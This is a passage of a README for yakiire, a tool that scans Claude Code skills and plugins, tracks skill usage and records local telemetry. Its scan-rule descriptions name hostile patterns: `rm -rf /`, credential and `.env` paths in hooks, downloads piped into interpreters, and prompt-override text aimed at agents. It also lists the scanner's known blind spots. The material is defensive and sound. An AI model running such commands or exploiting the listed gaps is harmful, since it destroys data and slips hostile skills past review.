| 2 | a usage error, a path that cannot be scanned (the other paths are still scanned and printed; an empty `PATH` is one: write `.` for the working folder), or an unexpected exception (`error: internal error (TypeName)` and nothing else); the scan options add a state folder that is not yours or not private, a baseline without a tier, a baseline file that cannot be read or is not valid, `--home` on its own (without `--record`, `--baseline` or `--skillspector`), an output file that is refused, and SkillSpector asked for while it is not enabled |
| 3 | nothing reaches `--fail-on` but some scan was incomplete: a file that could not be scanned (the six kinds above: over a limit, not text, not readable or changed during the scan), a tree that is too large, a folder that could not be hashed, or the 60 seconds a scan may take (`reason: partial_coverage` on standard error); an incomplete scan is `scan_status fail` in the report even when its band is `SAFE`; the same status ends a scan with a stale baseline, a baseline with no verified approval for its tier, or a SkillSpector run that was asked for and failed |

The precedence is 2, then 1, then 3, then 0. `scan text` has its own: 0 for a clean and complete text, 1 for any finding, 3 for an incomplete scan with no finding, 2 for a usage error or a file that cannot be read.

**Exit status 3 is not a pass.** The scan reads the files one after the other, `SKILL.md` first and the others in the order of their paths. When the cap of 10,000 findings or the 60 seconds stops it, the files after that point are not read, and the band printed above is the band of the files that were read. A file that sorts early and is noisy, or one of nothing but blank lines, can keep a later file from being read, so a gate has to treat status 3 as a failure, whatever the band is.

**A plugin.** `yakiire scan plugin PATH...` scans the whole tree as a plugin (manifest, hooks, code components, MCP files) and then each skill folder of it as a skill; the result is the worst band of them all, and the scan is complete only if all of them are. The command of each hook of the type `command` in `hooks/hooks.json` and in the `hooks` key of the manifest is read as code, with the escapes of its JSON decoded; a hook of another kind, a hooks file at another path and a file that is not valid JSON are read as text only ([SECURITY.md](SECURITY.md) lists them). A guard or hygiene hook that only mentions `rm -rf /`, `.env` or a credential path in a pattern or a test gets the findings that the same text has in a script, so a plugin with such a hook scans `CAUTION` and a plugin with two or more of them can scan `DO_NOT_INSTALL`: a false alarm that [SECURITY.md](SECURITY.md) lists. The skills of a plugin are the folders directly below its `skills` folder (matched in any letter case) that hold a `SKILL.md` (in any letter case), without a leading dot, the first 500 by name. `lint` finds the skills of a plugin by different rules, on purpose: it matches `skills` exactly and follows a link whose real path stays inside the repository, while `scan` never follows a link, reports it (`SCAN-AST-003`) and lists no skill behind it. A plugin with a linked skill folder, or a folder spelled `Skills`, can therefore give two different lists.

**A text.** `yakiire scan text [FILE]` runs the eight text rules (override phrases, hidden characters, concealment, whitespace padding, base64 blobs, external instructions, a credential file, a secret-shaped string) on standard input or on `FILE`. It reads at most 4 x `--max-chars` + 4 bytes (`--max-chars` is 1,048,576 by default); a text over the limit, or one that is not UTF-8, is not scanned at all (never a prefix of it) and the scan is incomplete. `--surface code` reads the text as code instead of prose.

**Comments that allow a finding.** A suppression comment has to sit on one line (see `lint` above). The scan lets exactly that one-line grammar through when it looks for long hidden HTML comments, and nothing else: a comment broken over two lines is no allow-list and `SCAN-INJ-003` reports it.

**A folder you do not trust.** Scan it with the `yakiire` command (or `yk`) from outside the folder: `yakiire scan skill path/to/folder`. Do not run `python -m yakiire` from inside it: Python puts the current folder first on its import path, so a file in it named `yakiire/`, `typer.py` or `json.py` would run with your rights before yakiire starts. The console script does not do that.

### Check yakiire itself

`yakiire doctor` looks at yakiire's own state and says what it found, a line for each check. The checks of the module `core` are `home` (the state folder), `config` (the settings file) and `db` (the database). The module `install` has `agents-detected`, `marketplace-fresh`, `drift`, `lock-consistent`, `duplicates` and `listing-budget`, and the module `telemetry` has `db-modes`, `pseudonym-key` and `otel-log-env`. Every line starts with a status word: `pass`, `warn` (counted, but not a failure), `fail`, or `skip` (there is nothing to check yet, or the module is not built). The exit status is 0 when no check fails, 1 when a check fails and 2 for a usage error, so a `warn` or a `skip` never changes it. `--module NAME` runs only the checks of the modules you name (repeat it; asking for `gateway`, `papercut` or `scan` is a usage error, since they have no doctor checks yet), `--json` prints the report `yakiire.doctor-report/1` on a line of its own, and `--home PATH` names the state folder (an absolute path; the default is `$YAKIIRE_HOME`, else `~/.yakiire`). A plain run lists each of those modules as `skip`, so that a green report is not read as "everything was checked".

`doctor` reads `config.yaml`, the 16 bytes at the start of `yakiire.db` and the state files under `state/` in the state folder, and the folders that those files record as installed (such a folder can belong to an agent, under `~/.claude` for example; nothing in this version records any). It also looks at the permission bits of the database files and of the pseudonym key, and at the names of the `OTEL_LOG_*` variables. It reads no session file and no `settings.json`. It writes nothing and creates nothing, not even the state folder; it opens no database, so it cannot disturb a database that is in use; and it makes no network connection. A test runs the real command under the audit hook of Python and compares the folders before and after. Because it never opens the database, the check `db` passes on the header alone and says that the schema is not checked.

What `doctor` does not do: it does not judge what `config.yaml` says beyond its shape (a valid file can still be unwise), it does not repair or create anything, and it says nothing about `lint` or `scan`, which work with or without these files. The status words, the names of the checks and the shape of the report are this project's own proposal: the specification of the command gives its options `--module` and `--json` and its exit statuses, and nothing more.

The settings file is `config.yaml` directly inside the state folder, and nowhere else: not in the working folder, not in a skill or plugin folder you scan, not in a `.yakiire` folder of a project. It is read as hostile text: YAML 1.2, at most 256 KiB, UTF-8 without a NUL byte, never a link, a pipe or a folder, and no alias, merge key or custom tag. A switch must be a YAML 1.2 boolean: `true` or `false`, and also `True`, `TRUE`, `False` and `FALSE`, which YAML 1.2 reads the same way. Any other spelling is refused and not guessed at: `yes`, `on`, `"false"` and `tRUE` are errors. An unknown key is refused, in `scanner` and `discover` as well as at the top. The top-level keys are `discover`, `papercuts`, `signals`, `scanner` and `ablate` (`trace` and `route` are refused for now). Only `yakiire doctor` reads the file today, and for it a refused file is a `fail` that names the file and the place of the problem (a key and the kind of value expected there, or a line and a column) and never shows a value.

### Lock the skills you reviewed

`yakiire lock` keeps `skills.lock`, the record of the skills you reviewed and approved, and checks what is installed against it. Every approval and change is also written to an append-only ledger in the state folder. A lock entry records a review; it does not show that a skill is harmless, because the scan behind it is static. An approval needs your own terminal and a challenge typed back: that prevents accidents and is not a security boundary ([SECURITY.md](SECURITY.md) says what it does not stop). The help of `yakiire lock` lists the rules in full.

| command | what it does |
|---|---|
| `lock status` | Show what skills.lock holds and whether anything in it is revoked. |
| `lock ledger show` | Check the ledger chain, then list the newest events. |
| `lock ledger verify` | Recompute the ledger chain and compare it with its copy. |
| `lock policy show` | Show the policy in force: the user policy tightened by the project's. |
| `lock policy check FILE` | Check that one policy file is valid. |
| `lock check PATH` | Ask the install gate what it would do with a skill folder. |
| `lock approve KEY` | Approve one lock entry by its exact folder hash, at your terminal. |
| `lock remove KEY` | Remove one entry from skills.lock. |
| `lock add PATH` | Scan a skill folder and lock it, when the install gate allows it. |
| `lock verify` | Check that what is on disk still matches what skills.lock approved. |
| `lock diff KEY` | List the files that differ between a locked entry and a folder or a hash. |
| `lock revoke` | Revoke a hash, name, publisher or signer, or import a revocation feed. |
| `scan baseline add` | Turn a scan report into a baseline file and approve it, at your terminal. |

## Related: Claude Code's own `/skill-doctor`

Claude Code has a built-in `/skill-doctor` (its documentation says version 2.1.252 or later; the release notes announce it in 2.1.261). The documentation says it shows what each skill costs in context and how often it is used, flags skills that were never invoked, and lists plugins not used recently (it is not available when Claude Code skips feature-flag fetching, which the documentation says it does with `DO_NOT_TRACK`, `DISABLE_TELEMETRY`, `CLAUDE_CODE_DISABLE_NONESSENTIAL_TRAFFIC` or `CLAUDE_CODE_DISABLE_FEATURE_FLAGS` set, on a third-party provider such as Amazon Bedrock, Claude Platform on AWS, Google Cloud's Agent Platform or Microsoft Foundry, and in a Claude apps gateway session; it leaves out bundled and enterprise skills). Its documentation does not state a time window, a split between model-chosen and typed calls, or machine-readable output, and it does not say how skills switched off in `skillOverrides` are treated. yakiire is a separate, offline, read-only command with a window you choose, that split, `--json` output and a count of skills you switched off, so the two can disagree; if `/skill-doctor` works for you, read both. yakiire reads the session files directly, so it works in the sessions where `/skill-doctor` is unavailable. It says nothing about context cost.

## What it reads, and what it keeps

`top` and `unused` are read-only (with their default source): they write nothing, create no state directory and make no network connection. `top` reads only the session files under `~/.claude/projects` (or `$CLAUDE_CONFIG_DIR/projects`, `<--config-dir>/projects`, or the directory you pass with `--projects-dir`), to find skill calls and typed commands. `unused` and `top --all` (a plain `top` does not) read those and also:

- the `settings.json` in your config directory: the file is parsed whole (one over 8 MiB is treated as unreadable, with a note), but only `skillOverrides` and `enabledPlugins` are used and the rest is discarded, never printed or stored;
- whether `settings.json` in your config directory and `.claude/settings.local.json` in the folder you run it from exist (to say so in a note; the second file is never opened);
- the plugin registry (`plugins/installed_plugins.json`) and the names of the skill folders in your own `skills/`, in each installed plugin (at the path the registry records) and in any `--skills-dir`. They check that a `SKILL.md` exists but never read it. A folder the registry names is read wherever it points (an absolute path, or one relative to the folder you run from), and a symlinked skill folder is followed. The output names the skills and plugins it lists, including private ones and ones never used: check it before pasting it anywhere.

`lint check` and the `scan` commands read the folders you name (and, for `lint`, a `yakiire-lint.toml`); they read no session file and no `settings.json`. A `scan` given `--baseline` or `--skillspector` also reads the state folder (its ledger for `--baseline`, its config file for `--skillspector`). What each one reads, and what `lint check --output` and `--record` write, is in [Check a skill folder](#check-a-skill-folder) and [Scan a skill](#scan-a-skill); the `scan` commands write only what `--output` and `--record` name, apart from scan baseline add, which writes the baseline file (in a default place unless you name another) and a row of the ledger, and only after you approve at your terminal. The names and paths they print are escaped as described below, and the excerpt of a scan finding is cut to 80 characters and passed through the redaction helper, which does not catch every secret ([SECURITY.md](SECURITY.md) says which).

Message text, tool inputs and results, arguments and working directories are never copied into any output. Skill names must look like names (ASCII letters and digits, `.`, `_`, `-`, starting with a letter or digit, each part up to 64 characters, with an optional `plugin:` prefix); anything else, including names with accented or non-Latin letters, is shown as `invalid:<hash>` (that covers names the model sent and the spool: a typed command whose name has characters outside letters, digits and `. _ - :` is not counted, and a skill folder on disk whose name does not look like a name is not listed: `unreadable` counts it, with a note). A secret that happens to look like a name would be shown as it is; see [SECURITY.md](SECURITY.md). One note does print a path: when a session file or folder cannot be opened or listed, it names the first three, relative to the sessions folder and with control characters escaped. Claude Code names a project's folder after its working directory, so check that line before pasting the output anywhere. The `scanning` line and the note about `settings.json` also print the path of your config directory (with control characters escaped).

Results go to stdout. `scanning...` and every `note:` line go to stderr, so `--json` is one clean JSON document you can pipe. With `--json` the notes are not printed; the same facts are fields (for example `transcript_files_read`, `eval_excluded`, `unreadable_files`, `symlinks_skipped`, `special_skipped`, `oldest_session_file` and, for the spool, `spool_capped`), except that a spool which began inside the window, the names of files that could not be opened, a missing `settings.json`, a project `settings.local.json` and the count of zero rows (count the rows yourself) have no field. `unused` prints its own `showing N of M` line under the table, on stdout; `top` prints its line on stderr. With `--json`, `top` sets `truncated` to true when `--limit` cut the list, and `skills_total` counts every row before it, or with `--only` the rows the filter kept (`unused` has `truncated` and `never_used` instead). `top --by agent|user` adds `by` after `window_days` (it is left out of the default and of an explicit `--by usage` without `--all`, so a missing `by` means `usage`); `top --all` also adds `by`, `available` and the inventory fields of `unused --json` (`switched_off`, `switched_off_skills`, `plugins_read`, `plugins_disabled`, `disabled_plugin_skills`, `unreadable`, `settings_readable`, `skills_dirs_without_skills`) and an `origin` on every row (`null` for a name that is not among the skills found). The default `top --json` has none of these. On exit 2 `top` and `unused` print nothing on stdout (the message is on stderr), so a pipeline should check the exit code. `top` prints `(no skill invocations in the window)` on stdout when nothing was used, even when `--all` listed zero rows; a `--skills-dir` that does not exist or holds no skills gives a note and exit 0. A closed pipe (`yakiire ... | head`) ends the program quietly, as it does any Unix tool (a shell with `pipefail` then reports status 141), and the `note:` lines not yet printed are lost with it. Exit codes: 0 success; 2 for a usage or configuration problem (an unknown option, a missing `--config-dir` or `--projects-dir`, a state directory that was never initialised); 1 for a failed check (`hooks verify`, `scan hash --verify`), a refused hash (including a path that cannot be listed) or an operating-system error such as a state directory that cannot be written. `lint` and `scan` end with 0, 1, 2 or 3, and the numbers mean something else there: see their sections above.

## Limits you should know

- **Claude Code only**, and only what its session files still hold. Claude Code deletes session files after 30 days by default (`cleanupPeriodDays`; a shorter setting or a cleanup that runs early shortens it), so a longer `--days` finds nothing older. When the oldest session file was last written more than a day after the window starts, a note says where the history begins (`oldest_session_file` in `--json`).
- **Little data looks like "unused".** If Claude Code pruned old sessions, or you pointed at the wrong directory, nearly every skill shows as never used. A `note: read N transcript file(s)` line on stderr (with `--json`, the field `transcript_files_read`) says how many session files were read; check it before trusting a list. If no session file was written in the window, or there are none at all, a note says the result says nothing about use.
- **The transcript format is not a public contract.** Anthropic documents the session-file format as internal and subject to change in any release, and other tools that read it have broken after updates. yakiire counts the lines it cannot parse that mention a skill call or a command, and the files it cannot open (it names the first three), and says so; a damaged line that mentions neither is skipped without being counted (a line longer than 8 MiB is skipped and counted, but only in a file that mentions a skill call or a command somewhere; a file that mentions neither is skipped unread). If it reports files read but no skills at all, either you used no skills in the window or the format has changed: check a recent session before trusting the numbers.
- **Links are not followed.** Symlinked session files or folders and named pipes under the sessions folder are skipped, so a history kept behind a link is not counted; a note counts them (`symlinks_skipped`, `special_skipped`).
- **Typed commands are recognised in plain-text messages only.** yakiire looks for the whole command tag in the first 400 characters of a user message whose content is plain text, and counts it only when an expansion row follows within the next three rows (the output of a local command, or the next typed command, ends that search). A message whose content is a list of blocks is not examined. A name with characters outside letters, digits and `. _ - :` (an accented letter, a space) is ignored; a name made of allowed characters that fails the name rule is counted as `invalid:<hash>`. Another Claude Code version could write typed commands differently.
- **"Used" means seen by name** in the window. A skill used only under a different spelling counts as unused, and a skill you use once a quarter looks unused on a 28-day window.
- **Project skills** in `<project>/.claude/skills` are counted only when you pass `--skills-dir`.
- **It does not tell you whether a skill helped**, or whether it is safe to switch one off.
- **Large histories use memory.** The rows for skill calls and typed commands are held in memory while the files are read (a synthetic file made of nothing but skill calls took about 5 times its size), and with 256 or more session files in the window yakiire starts up to 8 worker processes.
- Custom commands you wrote yourself are not in the "available" list, but a typed one that expands into a skill or prompt is counted by `top`.
- **`lint` and `scan` are static.** They read files and never run them, so what a skill does when it runs and its text does not show is not found. A `gate PASS` means that no finding blocks at your tier and a `SAFE` result that no high or critical finding was found; both can list other findings, and neither says that the skill is good or safe. The scan works with regular expressions and a walk of the Python syntax tree; [SECURITY.md](SECURITY.md) lists what it cannot see, among other things that its reader of the frontmatter is not YAML (eight forms of a key or of a tool name escape it) and that base64 is decoded only to a depth of 2.
- **A limit that makes a result partial never ends in a quiet pass, but not every limit makes one partial.** A file over 8 MiB, a Python file over 256 KiB, a scan or a lint run that takes longer than 60 seconds, a `lint` link to a skill that leaves the repository, more than 500 skill folders in one `skills` folder and more than 10,000 findings each end in exit status 3 (or in 1, when something else failed) with a note on stderr or `complete no: ...` in the report. `lint` has limits that end differently: a `yakiire-lint.toml` over 64 KiB is a usage error (exit status 2), a line over 10,000 characters is not read and a note says so (exit status 0), and a skill folder of more than 10,000 entries, or one whose rules have read 500 files or 16 MiB, has its link and reference rules marked `skipped` in the JSON report and nothing else ([SECURITY.md](SECURITY.md) has the list).
- **The pattern rules flag some harmless text.** `curl URL | python3 -m json.tool --sort-keys` is read as running a download (`SCAN-EXEC-001`, critical; the pretty-printer is passed over only when it ends the command), a table row that starts with a pipe into a shell and has no closing pipe, below a line that holds `curl` or `wget` (`SCAN-EXEC-001`, critical; [SECURITY.md](SECURITY.md) says what the rule reads and what it does not), a download piped to `python3 -c`, `node -e` or a script and a decoded payload piped to an interpreter that only reads it as data (`SCAN-EXEC-001`, critical: the rule cannot tell an interpreter that reads its input from one that runs it), and a note that starts with the letters `MZ` as a Windows executable (`SCAN-AST-002`). Tests pin these; they are not fixed in this version.
- **`lint` and `scan` list a plugin's skills by different rules**, on purpose (see [Scan a skill](#scan-a-skill)), and a folder you do not trust is scanned from outside it with the `yakiire` command, never with `python -m yakiire` from inside it.
- **Not built yet:** an install gate that would decide from a policy and a scan whether a skill may be installed; a command that withdraws the approval of a baseline (the only command that records or withdraws the approval of a baseline is scan baseline add, and it only records an approval; nothing takes an approval back); a check that the state folder you name with `--home` is the default folder (the scan checks only that the folder is yours and private); and a command that reports a confidence interval for a count (the calculation exists as library code that no command calls yet). `lint` and `scan` work without any of them. The entry `external.skillspector` of the `--json` report is `null` unless the scan ran with `--skillspector`.

## Experimental: the hook collector

Reading transcripts needs no setup. There is also an opt-in collector, `yakiire-hook`, that you wire into Claude Code's hooks so that events are recorded as they happen. **It is experimental**: it runs inside the agent on every event, it has had much less real-world use than the commands above, and its hook events have been exercised with synthetic payloads and not tied to a particular Claude Code version.

```
yakiire telemetry init        # create the private state directory, collection OFF
yakiire telemetry enable      # turn collection on (edits no Claude Code settings)
yakiire telemetry hooks print # print the hook configuration; installing it is up to you
yakiire telemetry hooks verify
yakiire telemetry status
yakiire telemetry disable     # turn collection off again
```

What it does and does not do:

- It makes no network connection: events stay in the local spool.
- It never edits Claude Code's settings. `hooks print` prints JSON; you merge it into the `hooks` section of a Claude Code settings file yourself. The hook only sees the environment Claude Code gives it, so if you use a non-default state directory, pass its absolute path to `hooks print --home` (the hook ignores a relative path). `hooks verify` only checks that the hook program starts, prints nothing to stdout and exits 0 within 5 seconds: it runs the hook with `DO_NOT_TRACK=1`, so it does not test writing. After `enable`, using a skill and then running `yakiire telemetry top --source spool` shows whether an event arrived.
- Each event appends at most one short line (at most 4096 bytes) to `~/.yakiire/telemetry/spool/YYYYMMDD.jsonl` (private, mode 0600; the day is the UTC day). An event that would not fit is dropped, and so is input that is not valid JSON and an event whose spool file cannot be written (the hook never waits on a named pipe at the spool file, and does not write through a symlink or a hard link there or through a symlinked `telemetry` or `spool` folder); each writes a content-free error line to `telemetry/emitter-errors.jsonl` (which stops growing at 1 MiB), except when `telemetry` itself is a symlink: then the event is lost without an error line, and only `status` shows `emitting NO`. Tools that hard-link the state directory (`cp -al`, rsnapshot-style copies on the same disk) make the hook refuse that day's spool file until the next UTC day. The state directory, `telemetry` and `spool` need read permission, because the hook opens each folder on the way to its file. The hook prints nothing, exits 0 even on bad input, and took about 20 ms on the author's laptop.
- It stores only an allowlist of 28 fields (event name, time, session and tool-call ids, skill name, counts such as `args_len`, a random local user id). The values are checked for shape (short tokens), not for meaning. Prompts, arguments, tool inputs and results, working directories and file paths are not stored. With `hooks print --all-tools` it also logs the name of each tool called, and the MCP server name when Claude Code supplies one, as long as the name is at most 64 characters of letters, digits and `. _ - : / [ ]`; a longer name is logged as a tool call without a name. Nothing in this version shows those events: `top` and `unused` ignore them.
- The state directory holds `telemetry/identity.json` (the `enabled` consent flag, the random user id, an optional `team`, and an `endpoint` value that nothing uses) and the spool. `telemetry/emitter-errors.jsonl` appears only after an error, and `telemetry/dropped.count` only once a day's file has reached its cap (one byte per dropped event; no error line is written for those). If you create `state/installed-skills.json` (a plain file, or a symlink to one, of at most 1 MiB; anything else is ignored without a note), the hook reads it; this version never writes it. The state directory itself may be a symlink (a dotfile manager may link it into place); `telemetry` and `spool` may not.
- `DO_NOT_TRACK=1` or `YAKIIRE_TELEMETRY=off` makes it write nothing. `YAKIIRE_EVAL=1` marks events as eval traffic: they are left out of the numbers and `top --source spool` (or `unused --source spool`) says so on stderr; session files are never tagged. `status` tells you what a hook run from your current shell would do (Claude Code may start the hook with a different environment), and says `NO` when `telemetry` or `spool` is a symlink, when one of the state, `telemetry` or `spool` folders cannot be opened, or when today's spool file is not a plain file with a single name. No event is written before `enable` or after `disable`; after `disable` the hook still starts on every event and just writes nothing. (One exception: if `identity.json` exists but cannot be read, the hook records a content-free error line.)
- `top` and `unused` with `--source spool` read the newest day files first, skip day files last written more than a day before the window, count and skip a spool file that is a pipe, a link, a directory or over 128 MiB, and stop at a limit (200,000 events, 2,000,000 lines or 256 MiB) with a note.
- A day's file is capped at 64 MiB. yakiire never deletes the spool files, and the telemetry prune command removes old database rows only when you run it. To stop completely: run `disable`, delete the hook entries you merged into Claude Code's settings, delete the state directory (`~/.yakiire`, or whatever `--home` / `YAKIIRE_HOME` points at), and only then `uv tool uninstall yakiire` (hook entries left behind would point at a missing program). If you used the pipeline commands, stop a running telemetry serve before you delete the state directory, and remove the telemetry environment lines you added; a dashboard you built and a token file you placed yourself stay where you put them.
- The hook also treats `EVAL_YAKIIRE=1` as eval traffic, like `YAKIIRE_EVAL=1`.

### The telemetry pipeline

The pipeline is experimental, like the collector. It stores hook events and the log events of Claude Code's OpenTelemetry export in a local database and computes measures. Under `yakiire telemetry`: `ingest`, `rollup`, `measures`, `leaders`, `doctor`, `prune`, `otel-env`, `token` and `serve`. Under `yakiire dash`: `build` and `serve`. `telemetry serve` listens on `127.0.0.1:4318` and `dash serve` on `127.0.0.1:8767`, unless you pass `--port`; each runs until you stop it.

`enable` and `disable` are the switch of the hook and of the spool drain of `telemetry serve --spool-dir`. `telemetry serve` and `telemetry ingest` store events even if you never ran `enable`, though not with `DO_NOT_TRACK=1` set, and `disable` does not stop a running `serve`. To stop the pipeline, end `serve` with Ctrl-C and remove the environment lines you added for the export (those of `otel-env` and the token lines that `serve` prints); a shell or agent session that already has them keeps them until it ends.

`YAKIIRE_TELEMETRY=off` stops them as `DO_NOT_TRACK=1` does: under these switches `telemetry ingest` stores nothing and says why, and `telemetry serve` starts, says that nothing will be stored and refuses every post.

The dashboard and the read API (`serve --api`) show a user count below `3`, and the ratios built from it, as `<3`; `measures` and `leaders` are the owner view and show exact counts. `telemetry prune` deletes database rows only when you run it, keeps a row that is exactly on its limit and never deletes a spool file. The sessions, the stored measures and the install and version history are not pruned.

| database rows | deleted when older than |
|---|---|
| tool events | `14` days |
| other events | `90` days |
| API requests | `90` days, or `3` days when their session has no skill invocation and a successful rollup covered their batch |
| batches | `90` days, when no event or API request points at them |
| skill invocations | `400` days |

## Development.

```
uv sync
uv run pytest -m "not slow"     # the tests that gate a change
uv run pytest                   # also runs the wall-clock timing tests, which need a quiet machine
uv run ruff check src tests && uv run ruff format --check src tests && uv run mypy src tests
```

Identifiers in comments such as `D-S05-9` or `[OWN:typed-dedupe]` point at a design document that is not published; they can be ignored.

The tests marked `slow` (redaction timing, hook latency and one transcript-scan timing test) are noisy on a loaded or shared machine, so CI reports them without gating on them.

## License

Apache-2.0, see `LICENSE`. Third-party attributions are in `NOTICE`.
